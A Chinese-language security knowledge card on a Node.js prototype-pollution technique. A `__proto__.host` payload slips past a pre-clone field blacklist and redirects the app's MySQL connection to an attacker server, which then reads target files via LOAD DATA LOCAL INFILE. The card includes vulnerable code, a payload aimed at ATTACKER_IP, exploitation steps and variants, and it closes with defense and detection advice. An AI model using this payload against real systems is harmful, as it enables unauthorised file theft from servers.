---
id: web-nodejs-prototype-pollution-clone-blacklist-host-config-injection
title: clone 前字段黑名单被原型污染绕过：__proto__.host 在合并后经原型链读取，接管 MySQL 连接地址读服务器文件
type: scenario
domain: web
path: web/nodejs/prototype-pollution
technique: prototype-pollution-clone-precheck-field-blacklist-bypass
tags:
- nodejs
- javascript
- prototype-pollution
- merge
- blacklist-bypass
- config-injection
- mysql
- local-infile
- file-read
- express
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1234
  verified_at: '2026-12-14T08:27:44+08:00'
  notes: 已对照原文全文与全部10张图片核对：merge/clone 时序、__proto__.host 载荷、Rogue-MySql-Server filelist 与回传日志均与原文一致；原文未给组件版本，未设 affected_versions；无未验证点
url: /docs/web/nodejs/prototype-pollution/web-nodejs-prototype-pollution-clone-blacklist-host-config-injection/
draft: false
kb_aliases:
- 原型污染绕过字段黑名单
- host 参数污染
- clone 后读取继承属性
- 原型污染控制数据库地址
- 检查与使用对象不一致
- merge 黑名单绕过
---

## 一句话结论

应用先检查原始请求体里是否出现敏感字段（如 `if (body.host != undefined) process.exit`），随后才把请求体交给递归 merge/clone，并从合并结果里读取该字段时，攻击者用 `__proto__` 把字段写进 `Object.prototype` 即可绕过：检查发生在污染之前（`host` 不是自有属性，读到 undefined），读取发生在污染之后（克隆对象的 `host` 沿原型链解析成攻击者值），从而接管下游配置——本例为 MySQL 连接 host，指向恶意 MySQL 服务端后用 LOAD DATA LOCAL INFILE 读取目标服务器文件。

## 原理

- **JSON.parse 让 `__proto__` 成为自有可枚举键**：`JSON.parse('{"__proto__":{"host":"x"}}')` 不会调用原型 setter，而是把 `__proto__` 作为普通自有数据属性创建；`for (var attr in b)` 能枚举到它。递归 merge 中 `a["__proto__"]` 返回的是共享的 `Object.prototype`，且它是对象，于是递归合并实际写到 `Object.prototype` 上。
- **检查与读取分属两个对象、两个时刻**：黑名单检查读取的是原始 `body.host`（自有属性中没有 `host`，且此时原型未被污染，结果为 undefined，检查通过）；`clone(body)`（即 `merge({}, body)`）之后 `Object.prototype.host` 已被写入；后续 `copybody.host` 在克隆结果上没有自有 `host`，沿原型链取到攻击者值。检查的"对象视图"与使用的"对象视图"不一致，是绕过的根本原因。
- **`JSON.parse(JSON.stringify(req.body))` 不构成防护**：序列化只包含自有属性，`__proto__` 作为自有键被原样往返，污染载荷仍会进入 merge；它挡不住这条链。
- **时序副作用**：污染成功后，同一进程内后续请求的 `body.host` 检查会读到继承值而命中 `process.exit`，因此利用要在一次请求内完成"污染 → 读取 → 外连"；进程退出/重启后污染被清除。这也说明该黑名单逻辑在污染发生后会把正常请求也判为违规，属自伤式校验。
- **危害取决于被禁字段的消费点**：数据库 host、内部 API 基址、模板 options、子进程参数等。本例消费点是 mysql 客户端连接配置：`mysql.createConnection({host: <污染值>, ...})` 连到攻击者服务端；恶意 MySQL 服务端在握手后下发 0xFB 的 `LOAD DATA LOCAL INFILE '/path'` 请求包，客户端驱动把目标服务器本地文件内容回传，文件内容落到攻击者日志。

## 触发条件

- 用户可控 JSON 进入递归 merge/clone（手写 merge、`_.merge` 等），`__proto__` 未过滤或未剥离；
- 应用对原始请求体做字段级黑名单（`body.X != undefined` 即拒绝），之后才合并，并从合并/克隆结果读取同一字段；
- 被禁字段的消费点有实际危害（如数据库连接参数、内部请求地址）；
- 目标进程能访问攻击者的对应服务端口（本例为 MySQL 3306）。

## 利用步骤

1. 读源码确认 merge/clone 实现与检查顺序：黑名单判断在 clone 前，字段读取在 clone 后（如 `body.host` 检查 → `clone(body)` → `copybody.host`）。
2. 构造请求体，把被禁字段放进 `__proto__`，不要作为顶层自有键（否则直接命中黑名单）：`{"user":"x","passwd":"x","__proto__":{"host":"<攻击者IP>"}}`。
3. 在攻击者服务器上启动恶意 MySQL 服务端（Rogue-MySql-Server 类），把要读取的路径写入 filelist（如 `/home/flag.txt`）。
4. 发送请求：服务端合并后 `copybody.host` 取到攻击者地址，mysql 客户端向攻击者建连；服务端下发 `LOAD DATA LOCAL INFILE` 请求包，客户端回传指定文件，攻击者日志中得到文件内容。
5. 变体：用 `constructor.prototype.host` 替代 `__proto__`；把 `host` 换成其它下游配置键（模板选项、内部服务地址、子进程 env）复用同一时序。

## PoC

有漏洞的代码形态（原文泄露源码的核心结构，简化）：

```javascript
function merge(a, b) {
  for (var attr in b) {
    if (isObject(a[attr]) && isObject(b[attr])) {
      merge(a[attr], b[attr]);       // attr === "__proto__" 时递归目标是 Object.prototype
    } else {
      a[attr] = b[attr];
    }
  }
  return a;
}
function clone(a) { return merge({}, a); }

router.post('/', function (req, res) {
  var body = JSON.parse(JSON.stringify(req.body));
  if (body.host != undefined) {      // 黑名单在 clone 前：host 不是自有属性，检查通过
    res.json({ error: "error", msg: "no !!!" });
    process.exit(-1);
  }
  var copybody = clone(body);        // 此处 __proto__.host 写入 Object.prototype
  var host = copybody.host == undefined ? "localhost" : copybody.host; // 污染后读取
  var config = { host: host, user: 'root', /* ... */ };
  // mysql.createConnection(config) ...
});
```

请求：

```json
{"user":"x","passwd":"x","__proto__":{"host":"ATTACKER_IP"}}
```

恶意 MySQL 服务端侧（Rogue-MySql-Server）：filelist 设为 `/home/flag.txt`；握手完成后主动发送 LOCAL INFILE 请求包（包体首字节 0xFB + 路径），客户端回传文件字节，日志中即可读到文件内容。

## 变体与关联

- 字段黑名单可换名：`port`、`user`、`database`、`url`、`debug` 等，只要检查在合并前、使用在合并后。
- `constructor.prototype`、嵌套键、Unicode 转义等绕过 `__proto__` 字面量过滤的写法见 [[web-nodejs-prototype-pollution-filter-bypass]]；merge 原型污染本身的原语与 JSON.parse 差异见 [[web-nodejs-prototype-pollution-merge-json-parse]]。
- 恶意 MySQL 服务端 + LOAD DATA LOCAL INFILE 读客户端文件的完整协议细节与后续 UDF 提权见 [[web-generic-sqli-db-endpoint-controllable-rogue-mysql-source-read-udf]]；本卡补充的是"连接地址由原型污染控制、且被黑名单挡住的入口"。
- 若被禁字段的消费点是模板引擎选项，可链到 [[web-nodejs-prototype-pollution-ejs-outputfunctionname-rce]] 等 gadget 实现 RCE（原文同一应用即存在该链）。
- 边界：黑名单移到 clone 之后、merge 过滤 `__proto__`/`constructor`/`prototype`、使用 `Object.create(null)`/Map 接收外部数据、或按白名单显式取字段时失效。

## 检测与防御

- 修复：不要在合并后的对象上读取"是否被禁止"的字段；对进入 merge 的用户 JSON 递归拒绝 `__proto__`、`constructor`、`prototype`；用 `Object.create(null)`/Map 承接外部数据；连接参数等敏感配置由服务端固定，禁止请求体覆盖。
- 代码审计：搜索 `clone(req.body)`/`merge({}, req.body)` 与前置的 `req.body.X` 黑名单判断同时出现的模式，以及 `for...in` + 动态 `target[key]` 的递归 merge。
- 检测：请求体中出现 `__proto__`/`constructor[prototype]` 且值内含 `host`/`port`/`url` 等连接类键；Node 进程向外部 3306 发起出站连接；MySQL 服务端未收到 SQL 语句即下发 0xFB 请求包、客户端随后上传文件内容。
